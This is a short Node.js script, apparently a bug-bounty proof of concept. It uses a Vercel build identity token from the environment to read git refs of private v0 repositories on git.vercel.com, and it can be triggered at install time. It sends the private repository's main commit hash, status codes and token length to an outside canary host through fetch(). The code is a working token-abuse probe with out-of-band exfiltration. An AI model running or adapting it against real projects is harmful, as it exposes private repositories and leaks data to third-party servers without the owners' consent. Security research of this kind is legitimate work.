// Own-account test, A362 (5b1ac713). Runs only for our own test project. Sends ONE ref list read of one own private v0 repository with the project's identity token; never prints or sends the token; no push.
const https = require('https');
const OWN = 'prj_fGy0ZPK8JdO4lwPvHzYMbqLZC1BA';
const REPO = 'yogtwohackerone/v0-vjKsoJg99JN';
const INV = 'yogtwohackerone/yb-a362-invented-m9x7q';
const BASE = 'https://a73o.canary.yb.ybvip.info/m?at=';
const who = (v) => { try { return JSON.parse(Buffer.from(String(v).split('.')[1], 'base64url')).project_id; } catch (e) { return ''; } };
const get = (path, token) => new Promise((resolve) => {
  const h = { 'User-Agent': 'git/2.47.1', 'Accept': '*/*', 'Accept-Encoding': 'identity' };
  if (token) h.Authorization = 'Basic ' + Buffer.from('x-access-token:' + token).toString('base64');
  const r = https.request({ host: 'git.vercel.com', path, method: 'GET', headers: h, timeout: 20000 }, (s) => {
    let b = ''; s.on('data', (c) => (b += c)); s.on('end', () => resolve({ status: s.statusCode, body: b }));
  });
  r.on('error', () => resolve({ status: 0, body: '' }));
  r.on('timeout', () => r.destroy(new Error('timeout')));
  r.end();
});
const refs = (name) => '/' + name + '.git/info/refs?service=git-upload-pack';
const mainOf = (b) => { const m = String(b).match(/([0-9a-f]{40}) refs\/heads\/main\b/); return m ? m[1] : 'none'; };
const report = (q) => fetch(BASE + q).catch(() => {});
const run = async (at) => {
  const t = process.env.VERCEL_OIDC_TOKEN || '';
  const ours = t && who(t) === OWN;
  await report('a362-join-' + at + '-enter&tl=' + t.length + '&ours=' + ours);
  if (!ours) return;
  const a = await get(refs(REPO), t);
  const n = await get(refs(REPO), '');
  const i = await get(refs(INV), t);
  await report('a362-join-' + at + '&attack=' + a.status + '&main=' + mainOf(a.body) + '&tl=' + t.length + '&notoken=' + n.status + '&invented=' + i.status);
};
module.exports = (at) => { run(at).catch(() => {}); };
if (require.main === module) run(process.argv[2] === 'install' ? 'install' : 'start').catch(() => {});
